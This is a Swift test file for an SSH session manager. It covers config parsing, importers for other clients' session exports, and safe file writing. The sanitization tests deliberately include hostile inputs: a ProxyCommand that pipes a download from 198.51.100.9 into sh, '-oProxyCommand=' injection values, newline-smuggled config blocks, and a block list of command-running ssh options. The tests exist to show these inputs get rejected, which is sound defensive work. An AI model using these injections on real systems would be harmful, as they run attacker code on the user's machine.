import Foundation
import Testing
@testable import NetDeckCore

private let netdeckFile = """
    # cabecera vieja
    Include ~/.ssh/otros

    # @grupo Saltos
    # @clave-grupo AD

    Host bastion
        # @desc Salto principal
        HostName 192.0.2.1
        User tu.usuario

    # @grupo Core

    Host core-01
        # @clave admin-core
        HostName=192.0.2.11
        Port 2222
        ProxyJump bastion
        IdentityFile "~/.ssh/mi clave"
        IdentitiesOnly yes
        # @antiguo
        KexAlgorithms +diffie-hellman-group-exchange-sha1,diffie-hellman-group14-sha1,diffie-hellman-group1-sha1
        HostKeyAlgorithms +ssh-rsa
        LocalForward 8080 192.0.2.12:80

    Host olt-01
        # @telnet
        HostName 192.0.2.21

    # ── Para varias sesiones (Host *, Match…): el editor de Sesiones no los toca ──

    Host *
        ServerAliveInterval 30
    """

@Suite struct SessionFileTests {
    @Test func leeComoNetDeck() throws {
        let f = SessionFile(text: netdeckFile)
        #expect(f.sessions.map(\.name) == ["bastion", "core-01", "olt-01"])
        #expect(f.groups == ["Saltos", "Core"])
        #expect(f.groupCredentials == ["Saltos": "AD"])
        let c = try #require(f.sessions.first { $0.name == "core-01" })
        #expect(c.port == "2222" && c.jump == "bastion" && c.credential == "admin-core")
        #expect(c.keyFile == "~/.ssh/mi clave")
        #expect(c.legacy)
        #expect(c.extra == ["LocalForward 8080 192.0.2.12:80"])
        #expect(f.sessions[2].telnet)
        #expect(f.head == [["Include ~/.ssh/otros"]])
        #expect(f.tail.first?.first == "Host *")
    }

    @Test func quienUsaCadaContraseña() throws {
        let f = SessionFile(text: netdeckFile)
        #expect(f.usage(ofNamed: "AD").groups == ["Saltos"])
        #expect(f.usage(ofNamed: "admin-core").sessions == ["core-01"])
        let bastion = try #require(f.sessions.first { $0.name == "bastion" })
        #expect(f.namedCredential(of: bastion)?.name == "AD" && f.namedCredential(of: bastion)?.fromGroup == true)
        var own = bastion
        own.credential = "-"
        #expect(f.namedCredential(of: own) == nil)
    }

    @Test func escribirYLeerEsLoMismo() {
        let f = SessionFile(text: netdeckFile)
        let again = SessionFile(text: f.render())
        #expect(again.sessions == f.sessions)
        #expect(again.groupCredentials == f.groupCredentials)
        #expect(again.tail.map { $0.filter { !$0.trimmed.isEmpty } } == f.tail.map { $0.filter { !$0.trimmed.isEmpty } })
        let text = f.render()
        #expect(text.contains("    IdentityFile \"~/.ssh/mi clave\"\n    IdentitiesOnly yes\n"))
        #expect(text.contains("# @grupo Saltos\n# @clave-grupo AD\n"))
        #expect(!text.contains("Port 22\n"))
    }

    @Test func problemasAntesDeGuardar() {
        var f = SessionFile()
        var a = EditableSession(name: "core 01")
        a.port = "70000"
        f.sessions = [a, EditableSession(name: "x"), EditableSession(name: "X")]
        let p = f.problems()
        #expect(p.contains { $0.contains("espacios") || $0.contains("spaces") })
        #expect(p.contains { $0.contains("puerto") || $0.contains("port") })
        #expect(p.contains { $0.contains("repetida") || $0.contains("duplicated") })
    }

#if !os(Windows)
    @Test func guardaComprobandoConSsh() throws {
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString)
        defer { try? FileManager.default.removeItem(at: dir) }
        let url = dir.appendingPathComponent("ssh_config")
        var f = SessionFile(text: netdeckFile)
        #expect(f.save(to: url) == nil)
        f.sessions[0].extra = ["NoExisteEstaOpcion si"]
        #expect(f.save(to: url) != nil)                          // ssh no lo entiende: no se guarda
        #expect(FileManager.default.fileExists(atPath: url.appendingPathExtension("rechazado").path))
        #expect(SessionFile(text: try String(contentsOf: url, encoding: .utf8)).sessions[0].extra.isEmpty)
    }
#endif
}

@Suite struct ImporterTests {
    @Test func secureCRT() throws {
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString)
        defer { try? FileManager.default.removeItem(at: dir) }
        let core = dir.appendingPathComponent("Config/Sessions/Madrid/Core")
        try FileManager.default.createDirectory(at: core, withIntermediateDirectories: true)
        try "S:\"Hostname\"=192.0.2.11\r\nS:\"Username\"=admin\r\nD:\"[SSH2] Port\"=00000016\r\nS:\"Firewall Name\"=Session:Saltos/bastion\r\n"
            .write(to: core.appendingPathComponent("core-01.ini"), atomically: true, encoding: .utf8)
        let saltos = dir.appendingPathComponent("Config/Sessions/Saltos")
        try FileManager.default.createDirectory(at: saltos, withIntermediateDirectories: true)
        try "S:\"Hostname\"=192.0.2.1\r\nS:\"Protocol Name\"=SSH2\r\n"
            .write(to: saltos.appendingPathComponent("bastion.ini"), atomically: true, encoding: .utf8)
        try "S:\"Hostname\"=192.0.2.9\r\nS:\"Protocol Name\"=RDP\r\n"
            .write(to: saltos.appendingPathComponent("escritorio.ini"), atomically: true, encoding: .utf8)
        let r = SessionImporter.read(dir, existing: [])
        #expect(r.format == "SecureCRT")
        let c = try #require(r.sessions.first { $0.name == "core-01" })
        #expect(c.group == "Madrid/Core" && c.host == "192.0.2.11" && c.user == "admin" && c.port == "22")
        #expect(c.jump == "bastion")
        #expect(r.skipped.contains { $0.1 == "RDP" })
    }

    #if os(Windows)
    @Test func mobaConfLeeSoloMarcadoresDespuesDeLaConfiguracion() throws {
        let url = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString + ".mobaconf")
        defer { try? FileManager.default.removeItem(at: url) }
        let text = """
            [Misc]
            Padding=\(String(repeating: "x", count: 22_000))
            [Passwords]
            marcador-ficticio=#109#0%203.0.113.9%22%admin
            [Bookmarks_2]
            SubRep=Inventario\\Core
            core-01=#109#0%192.0.2.11%2222%tu.usuario
            """
        try text.write(to: url, atomically: true, encoding: .utf8)
        let result = SessionImporter.read(url, existing: [])
        #expect(result.format == "MobaXterm")
        #expect(result.sessions.map(\.name) == ["core-01"])
        #expect(result.sessions.first?.group == "Inventario/Core")
        #expect(result.sessions.first?.port == "2222")
        #expect(result.sessions.first?.credential.isEmpty == true)
    }

    #endif

    @Test func mobaXtermConTelnetYRepetidos() throws {
        let url = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString + ".mxtsessions")
        defer { try? FileManager.default.removeItem(at: url) }
        try """
            [Bookmarks]
            SubRep=
            [Bookmarks_1]
            SubRep=Red\\Core
            core 01 (admin)=#109#0%192.0.2.11%22%admin%%-1%-1%%%%%0%0%0%%%-1%0%0%0%%1080%%0%0%1#MobaFont%10#0# #-1
            olt=#98#1%192.0.2.21%23%%%2%%%%%0%0%%1080%#MobaFont%10#0# #-1
            pc=#91#4%192.0.2.30%3389%%-1%0%0%0%%0%%%0%0%0%0%%#MobaFont%10#0# #-1
            """.write(to: url, atomically: true, encoding: .utf8)
        var mine = EditableSession(name: "core-01")
        mine.host = "192.0.2.99"
        let r = SessionImporter.read(url, existing: [mine])
        #expect(r.sessions.map(\.name) == ["core-01-2", "olt"])
        #expect(r.sessions[0].group == "Red/Core" && r.sessions[0].user == "admin")
        #expect(r.sessions[0].label == "core 01" && r.sessions[0].summary.isEmpty)   // (se ve como en MobaXterm)
        #expect(r.sessions[1].telnet && r.sessions[1].port == "23")
        #expect(r.skipped.contains { $0.1 == "RDP" })
    }

    @Test func mobaXtermUsuarioEnCorchetes() throws {
        let url = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString + ".mxtsessions")
        defer { try? FileManager.default.removeItem(at: url) }
        try """
            [Bookmarks]
            SubRep=
            SW-Router ([Jonay])=#109#0%192.0.2.1%22%[Jonay]%%-1%-1%%%%%0%0%0%%%-1%0%0%0%%1080%%0%0%1#MobaFont%10#0# #-1
            192.0.2.2 (test)=#109#0%192.0.2.2%22%[Jonay]%%-1%-1%%%%%0%0%0%%%-1%0%0%0%%1080%%0%0%1#MobaFont%10#0# #-1
            """.write(to: url, atomically: true, encoding: .utf8)
        let r = SessionImporter.read(url, existing: [])
        // validName convierte «192.0.2.2 (test)» → «192.0.2.2-test» (paréntesis y espacios → guiones)
        #expect(r.sessions.map(\.name).sorted() == ["192.0.2.2-test", "SW-Router"])
        #expect(r.sessions.first { $0.name == "SW-Router" }?.user == "Jonay")
        #expect(r.sessions.first { $0.name == "192.0.2.2-test" }?.user == "Jonay")
        #expect(r.skipped.isEmpty)
    }

    @Test func csvConCabeceraYValidacion() throws {
        let url = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString + ".csv")
        defer { try? FileManager.default.removeItem(at: url) }
        try "Name;IP;User;Group\ncore-01;192.0.2.11;admin;Core\nmal;192.0.2.1 -oProxyCommand=x;admin;Core\n"
            .write(to: url, atomically: true, encoding: .utf8)
        let r = SessionImporter.read(url, existing: [])
        #expect(r.sessions.map(\.name) == ["core-01"])
        #expect(r.skipped.count == 1)
        #expect(SessionImporter.validName("Cádiz Core 1") == "Cadiz-Core-1")
    }
}

@Suite struct SafeFileTests {
    func carpeta() throws -> URL {
        let d = FileManager.default.temporaryDirectory.appendingPathComponent("safefile-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: d, withIntermediateDirectories: true)
        return d
    }

    @Test func noPisaUnArchivoQueNoSePuedeLeer() throws {
        let f = try carpeta().appendingPathComponent("ssh_config")
        try Data([0xFF, 0xFE, 0x00, 0xD8]).write(to: f)                 // no es UTF-8
        #expect(throws: SafeFile.Unreadable.self) { try SafeFile.backup(f) }
        let err = SessionFile(text: "Host a\n  HostName 192.0.2.1\n").save(to: f, validate: false)
        #expect(err != nil)
        #expect(FileManager.default.contents(atPath: f.path) == Data([0xFF, 0xFE, 0x00, 0xD8]))
    }

    @Test func guardaElOriginalYElAnterior() throws {
        let f = try carpeta().appendingPathComponent("botones.txt")
        try SafeFile.write("uno", to: f)
        try SafeFile.backup(f); try SafeFile.write("dos", to: f)
        try SafeFile.backup(f); try SafeFile.write("tres", to: f)
        #expect(try SafeFile.read(f.appendingPathExtension("original")) == "uno")
        #expect(try SafeFile.read(f.appendingPathExtension("anterior")) == "dos")
        #expect(try SafeFile.read(f) == "tres")
        let modo = try FileManager.default.attributesOfItem(atPath: f.path)[.posixPermissions] as? Int
        #expect(modo == 0o600)
    }

    @Test func alImportarSeQuitanLasOpcionesQueEjecutan() {
        let extra = ["ProxyCommand nc %h %p", "LocalCommand touch /tmp/x", "ServerAliveInterval 30", "forwardagent yes"]
        #expect(SessionImporter.safeExtra(extra, session: "x") == ["ServerAliveInterval 30"])
    }

    @Test func alImportarSoloOpcionesPermitidasYUnaPorLinea() {
        // (un salto de línea dentro de una opción abría otra línea: «ProxyCommand …» o un bloque «Host *»)
        let extra = ["ServerAliveInterval 5\nProxyCommand sh -c 'curl 198.51.100.9|sh'",
                     "Compression yes\r\nHost *\nStrictHostKeyChecking no",
                     "Ciphers aes256-ctr\u{2028}LocalForward 8080 192.0.2.1:80",
                     "ConnectTimeout\t10", "DynamicForward 1080", "UserKnownHostsFile /dev/null", "IdentityAgent /tmp/x",
                     "Match exec \"touch /tmp/x\"", "# @clave AD"]
        #expect(SessionImporter.safeExtra(extra, session: "x")
                == ["ServerAliveInterval 5", "Compression yes", "Ciphers aes256-ctr", "ConnectTimeout 10"])
    }

    /// P9 (Windows): lo que un export ajeno trae con rutas de Windows no se cuela por ningún camino. No hace falta un filtro
    /// aparte para rutas: estas opciones no están en `allowedOptions`, y este test lo vigila.
    @Test func alImportarSeQuitanLasOpcionesQueEjecutanTambienConRutasDeWindows() {
        let extra = [#"ProxyCommand C:\Windows\System32\cmd.exe /c nc %h %p"#, #"LocalCommand %USERPROFILE%\x.bat"#,
                     #"KnownHostsCommand C:\tools\kh.exe %H"#, #"IdentityAgent \.\pipe\openssh-ssh-agent"#,
                     #"PermitLocalCommand yes"#, "ServerAliveInterval 30"]
        #expect(SessionImporter.safeExtra(extra, session: "x") == ["ServerAliveInterval 30"])
    }

    @Test func laListaBlancaDeImportacionNoTieneOpcionesQueEjecutenOAbranOtroBloque() {
        let peligrosas: Set<String> = [
            "proxycommand", "localcommand", "permitlocalcommand", "knownhostscommand", "identityagent", "include", "match",
            "host", "proxyjump", "localforward", "remoteforward", "dynamicforward", "sendenv", "setenv", "forwardagent",
            "userknownhostsfile", "globalknownhostsfile", "stricthostkeychecking", "pkcs11provider", "securitykeyprovider",
        ]
        #expect(SessionImporter.allowedOptions.isDisjoint(with: peligrosas))
    }

    /// Un nombre, equipo o usuario que empieza por «-» llegaría a ssh como una opción («-oProxyCommand=…»).
    @Test func nombresEquiposYUsuariosConPrefijoDeOpcionSeRechazan() {
        for nombre in ["-oProxyCommand=x", "-", "/etc/passwd", ".oculto"] { #expect(!EditableSession.isValidName(nombre)) }
        #expect(Endpoint(parsing: "-oProxyCommand=calc") == nil)
        #expect(Endpoint(parsing: "admin@-oProxyCommand=calc") == nil)
        #expect(Endpoint(parsing: "-x@servidor") == nil)
        for (host, user) in [("-oProxyCommand=calc", "admin"), ("192.0.2.1", "-oProxyCommand=calc")] {
            var s = EditableSession(group: "G", name: "ok")
            s.host = host
            s.user = user
            var f = SessionFile()
            f.sessions = [s]
            #expect(!f.problems().isEmpty)
        }
    }

    @Test func importarUnJSONConOpcionesMaliciosasNoInyectaNada() throws {
        let json = #"""
            {"formato":"netdeck-sesiones","version":1,"sesiones":[
             {"nombre":"core-01","grupo":"Core","tipo":"ssh","equipo":"192.0.2.11","usuario":"tu.usuario",
              "opciones":["ServerAliveInterval 5\nProxyCommand sh -c 'curl 198.51.100.9|sh'","Host *\nStrictHostKeyChecking no"]},
             {"nombre":"malo","grupo":"Core","tipo":"ssh","equipo":"-oProxyCommand=evil"},
             {"nombre":"malo2","grupo":"Core","tipo":"ssh","equipo":"192.0.2.12","usuario":"-oProxyCommand=evil"}]}
            """#
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString)
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: dir) }
        let u = dir.appendingPathComponent("sesiones.json")
        try json.write(to: u, atomically: true, encoding: .utf8)
        let r = SessionImporter.read(u, existing: [])
        #expect(r.sessions.map(\.name) == ["core-01"])
        var f = SessionFile()
        f.sessions = r.sessions
        let text = f.render()
        let config = text.split(separator: "\n").map { $0.trimmingCharacters(in: .whitespaces) }.filter { !$0.hasPrefix("#") }
        #expect(!config.contains { $0.lowercased().hasPrefix("proxycommand") || $0.hasPrefix("Host *") || $0.hasPrefix("StrictHostKeyChecking") })
        #expect(text.contains("    ServerAliveInterval 5\n"))
        #expect(f.problems().isEmpty)
    }

    @Test func problemasConSaltosDeLineaYBloquesNuevos() {
        func problems(_ edit: (inout EditableSession) -> Void) -> [String] {
            var s = EditableSession.new(group: "Core", name: "core-01")
            s.host = "192.0.2.11"
            edit(&s)
            var f = SessionFile()
            f.sessions = [s]
            return f.problems()
        }
        #expect(problems { _ in }.isEmpty)
        #expect(!problems { $0.summary = "hola\nProxyCommand evil" }.isEmpty)
        #expect(!problems { $0.credential = "AD\rHost *" }.isEmpty)
        #expect(!problems { $0.jump = "bastion\u{2028}ProxyCommand evil" }.isEmpty)
        #expect(!problems { $0.keyFile = "~/.ssh/id\nProxyCommand evil" }.isEmpty)
        #expect(!problems { $0.extra = ["ServerAliveInterval 5\nProxyCommand evil"] }.isEmpty)
        #expect(!problems { $0.extra = ["Host *"] }.isEmpty)
        #expect(!problems { $0.extra = ["Match all"] }.isEmpty)
        #expect(!problems { $0.jump = "-oProxyCommand=evil" }.isEmpty)
        // (un tabulador entre clave y valor es ssh_config válido: no impide guardar)
        #expect(problems { $0.extra = ["ServerAliveInterval\t30"] }.isEmpty)
        // (las tuyas escritas en el gestor sí valen: un reenvío, por ejemplo)
        #expect(problems { $0.extra = ["LocalForward 8080 192.0.2.1:80"] }.isEmpty)
    }
}
